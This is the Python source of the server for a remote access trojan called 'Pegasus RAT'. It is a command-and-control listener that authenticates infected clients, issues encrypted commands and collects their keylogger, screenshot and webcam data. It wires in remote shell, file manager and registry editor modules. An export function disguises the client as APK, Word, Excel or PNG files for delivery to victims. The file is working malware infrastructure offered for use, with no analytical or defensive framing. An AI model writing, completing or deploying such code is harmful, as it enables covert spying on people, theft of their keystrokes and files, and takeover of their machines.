#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Pegasus RAT Server

File: server.py
Author: Pegasus Team
Description: Main server component for Pegasus Remote Administration Tool
"""

import os
import sys
import socket
import threading
import json
import time
import logging
from datetime import datetime

# Add parent directory to path for imports
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

# Import server modules
from server.gui import server_gui
from server.utils import encryption, logging_utils, export_utils
from server.modules import (
    remote_desktop,
    file_manager,
    process_manager,
    keylogger,
    screenshot,
    webcam,
    remote_shell,
    system_info,
    registry_editor,
    network_monitor
)

# Configure logging
logging_utils.setup_logging()
logger = logging.getLogger("pegasus_server")

class PegasusServer:
    """Main server class for Pegasus RAT"""
    
    def __init__(self, host='0.0.0.0', port=8080):
        """Initialize the server
        
        Args:
            host (str): Host address to bind to
            port (int): Port to listen on
        """
        self.host = host
        self.port = port
        self.server_socket = None
        self.clients = {}
        self.client_count = 0
        self.running = False
        self.gui = None
        
        # Initialize encryption
        self.encryption = encryption.Encryption()
        
        # Initialize modules
        self.modules = {
            'remote_desktop': remote_desktop.RemoteDesktop(),
            'file_manager': file_manager.FileManager(),
            'process_manager': process_manager.ProcessManager(),
            'keylogger': keylogger.Keylogger(),
            'screenshot': screenshot.Screenshot(),
            'webcam': webcam.Webcam(),
            'remote_shell': remote_shell.RemoteShell(),
            'system_info': system_info.SystemInfo(),
            'registry_editor': registry_editor.RegistryEditor(),
            'network_monitor': network_monitor.NetworkMonitor()
        }
        
        # Initialize export utilities
        self.export = export_utils.ExportUtils()
    
    def start_server(self):
        """Start the server and listen for connections"""
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(5)
            self.running = True
            
            logger.info(f"Server started on {self.host}:{self.port}")
            
            # Start accepting connections in a separate thread
            accept_thread = threading.Thread(target=self.accept_connections)
            accept_thread.daemon = True
            accept_thread.start()
            
            return True
        except Exception as e:
            logger.error(f"Failed to start server: {str(e)}")
            return False
    
    def stop_server(self):
        """Stop the server and disconnect all clients"""
        self.running = False
        
        # Disconnect all clients
        for client_id in list(self.clients.keys()):
            self.disconnect_client(client_id)
        
        # Close server socket
        if self.server_socket:
            self.server_socket.close()
            self.server_socket = None
        
        logger.info("Server stopped")
    
    def accept_connections(self):
        """Accept incoming client connections"""
        while self.running:
            try:
                client_socket, address = self.server_socket.accept()
                client_id = self.client_count
                self.client_count += 1
                
                # Start a new thread to handle the client
                client_thread = threading.Thread(
                    target=self.handle_client,
                    args=(client_socket, address, client_id)
                )
                client_thread.daemon = True
                client_thread.start()
                
                logger.info(f"New connection from {address[0]}:{address[1]} (ID: {client_id})")
            except Exception as e:
                if self.running:
                    logger.error(f"Error accepting connection: {str(e)}")
                time.sleep(0.1)
    
    def handle_client(self, client_socket, address, client_id):
        """Handle communication with a client
        
        Args:
            client_socket (socket): Client socket object
            address (tuple): Client address (host, port)
            client_id (int): Unique client ID
        """
        # Perform initial handshake and authentication
        if not self.authenticate_client(client_socket, client_id):
            client_socket.close()
            return
        
        # Add client to the list
        client_info = {
            'socket': client_socket,
            'address': address,
            'hostname': '',
            'os': '',
            'username': '',
            'connected_time': datetime.now(),
            'active_modules': set()
        }
        
        self.clients[client_id] = client_info
        
        # Update GUI if available
        if self.gui:
            self.gui.update_client_list()
        
        # Receive system information
        try:
            system_info = self.receive_data(client_socket)
            if system_info:
                client_info['hostname'] = system_info.get('hostname', '')
                client_info['os'] = system_info.get('os', '')
                client_info['username'] = system_info.get('username', '')
                
                # Update GUI if available
                if self.gui:
                    self.gui.update_client_list()
        except Exception as e:
            logger.error(f"Error receiving system info from client {client_id}: {str(e)}")
        
        # Main communication loop
        while self.running and client_id in self.clients:
            try:
                # Receive data from client
                data = self.receive_data(client_socket)
                if not data:
                    break
                
                # Process the received data
                self.process_client_data(client_id, data)
            except Exception as e:
                logger.error(f"Error communicating with client {client_id}: {str(e)}")
                break
        
        # Disconnect client
        self.disconnect_client(client_id)
    
    def authenticate_client(self, client_socket, client_id):
        """Authenticate a client connection
        
        Args:
            client_socket (socket): Client socket object
            client_id (int): Unique client ID
            
        Returns:
            bool: True if authentication successful, False otherwise
        """
        try:
            # Exchange encryption keys
            public_key = self.encryption.get_public_key()
            client_socket.sendall(public_key.encode())
            
            # Receive client's public key
            client_public_key = client_socket.recv(4096).decode()
            self.encryption.set_client_key(client_id, client_public_key)
            
            # Send authentication challenge
            challenge = self.encryption.generate_challenge()
            encrypted_challenge = self.encryption.encrypt(challenge, client_public_key)
            client_socket.sendall(encrypted_challenge)
            
            # Receive response
            response = client_socket.recv(4096)
            decrypted_response = self.encryption.decrypt(response)
            
            # Verify response
            if decrypted_response == challenge:
                # Authentication successful
                client_socket.sendall(self.encryption.encrypt("AUTH_SUCCESS", client_public_key))
                return True
            else:
                # Authentication failed
                client_socket.sendall(self.encryption.encrypt("AUTH_FAILED", client_public_key))
                return False
        except Exception as e:
            logger.error(f"Authentication error with client {client_id}: {str(e)}")
            return False
    
    def send_command(self, client_id, command, data=None):
        """Send a command to a client
        
        Args:
            client_id (int): Client ID
            command (str): Command to send
            data (dict, optional): Additional data to send with the command
            
        Returns:
            bool: True if command sent successfully, False otherwise
        """
        if client_id not in self.clients:
            logger.error(f"Client {client_id} not found")
            return False
        
        try:
            client_socket = self.clients[client_id]['socket']
            
            # Prepare command data
            command_data = {
                'command': command,
                'data': data or {}
            }
            
            # Encrypt and send the command
            encrypted_data = self.encryption.encrypt(json.dumps(command_data))
            client_socket.sendall(encrypted_data)
            
            return True
        except Exception as e:
            logger.error(f"Error sending command to client {client_id}: {str(e)}")
            self.disconnect_client(client_id)
            return False
    
    def receive_data(self, client_socket):
        """Receive and decrypt data from a client
        
        Args:
            client_socket (socket): Client socket object
            
        Returns:
            dict: Received data as a dictionary, or None if error
        """
        try:
            # Receive data size first (4 bytes)
            size_data = client_socket.recv(4)
            if not size_data or len(size_data) < 4:
                return None
            
            # Convert size bytes to integer
            data_size = int.from_bytes(size_data, byteorder='big')
            
            # Receive actual data
            received_data = b''
            while len(received_data) < data_size:
                chunk = client_socket.recv(min(4096, data_size - len(received_data)))
                if not chunk:
                    return None
                received_data += chunk
            
            # Decrypt the data
            decrypted_data = self.encryption.decrypt(received_data)
            
            # Parse JSON data
            return json.loads(decrypted_data)
        except Exception as e:
            logger.error(f"Error receiving data: {str(e)}")
            return None
    
    def process_client_data(self, client_id, data):
        """Process data received from a client
        
        Args:
            client_id (int): Client ID
            data (dict): Received data
        """
        if not data or not isinstance(data, dict):
            return
        
        # Extract message type and content
        msg_type = data.get('type')
        content = data.get('content')
        
        if not msg_type:
            return
        
        # Process based on message type
        if msg_type == 'response':
            # Handle response to a command
            command = data.get('command')
            if command and command in self.modules:
                self.modules[command].handle_response(client_id, content)
        
        elif msg_type == 'event':
            # Handle client-initiated event
            event_type = data.get('event_type')
            if event_type:
                self.handle_client_event(client_id, event_type, content)
        
        elif msg_type == 'error':
            # Handle error from client
            error_msg = data.get('error')
            command = data.get('command')
            logger.error(f"Error from client {client_id} for command {command}: {error_msg}")
            
            # Update GUI if available
            if self.gui:
                self.gui.show_error(f"Error from client {client_id}: {error_msg}")
    
    def handle_client_event(self, client_id, event_type, content):
        """Handle an event initiated by a client
        
        Args:
            client_id (int): Client ID
            event_type (str): Type of event
            content (dict): Event content
        """
        logger.info(f"Received event '{event_type}' from client {client_id}")
        
        # Handle different event types
        if event_type == 'keylogger_data':
            self.modules['keylogger'].process_data(client_id, content)
        
        elif event_type == 'screenshot_data':
            self.modules['screenshot'].process_data(client_id, content)
        
        elif event_type == 'webcam_data':
            self.modules['webcam'].process_data(client_id, content)
        
        elif event_type == 'system_alert':
            # Handle system alerts (e.g., low battery, new USB device)
            alert_type = content.get('alert_type')
            alert_msg = content.get('message')
            
            logger.warning(f"System alert from client {client_id}: {alert_type} - {alert_msg}")
            
            # Update GUI if available
            if self.gui:
                self.gui.show_alert(client_id, alert_type, alert_msg)
    
    def disconnect_client(self, client_id):
        """Disconnect a client
        
        Args:
            client_id (int): Client ID to disconnect
        """
        if client_id not in self.clients:
            return
        
        try:
            # Close the socket
            self.clients[client_id]['socket'].close()
        except Exception as e:
            logger.error(f"Error closing socket for client {client_id}: {str(e)}")
        
        # Remove from clients dictionary
        del self.clients[client_id]
        
        logger.info(f"Client {client_id} disconnected")
        
        # Update GUI if available
        if self.gui:
            self.gui.update_client_list()
    
    def export_client(self, export_type, options=None):
        """Export client to different formats
        
        Args:
            export_type (str): Type of export (apk, doc, xls, png)
            options (dict, optional): Export options
            
        Returns:
            str: Path to the exported file, or None if export failed
        """
        try:
            if export_type == 'apk':
                return self.export.export_to_apk(options)
            elif export_type == 'doc':
                return self.export.export_to_doc(options)
            elif export_type == 'xls':
                return self.export.export_to_xls(options)
            elif export_type == 'png':
                return self.export.export_to_png(options)
            else:
                logger.error(f"Unknown export type: {export_type}")
                return None
        except Exception as e:
            logger.error(f"Export error ({export_type}): {str(e)}")
            return None
    
    def start_gui(self):
        """Start the server GUI"""
        self.gui = server_gui.ServerGUI(self)
        self.gui.start()


def main():
    """Main function to start the server"""
    server = PegasusServer()
    
    # Start the server
    if server.start_server():
        # Start the GUI
        server.start_gui()
    else:
        logger.critical("Failed to start server. Exiting...")
        sys.exit(1)


if __name__ == "__main__":
    main()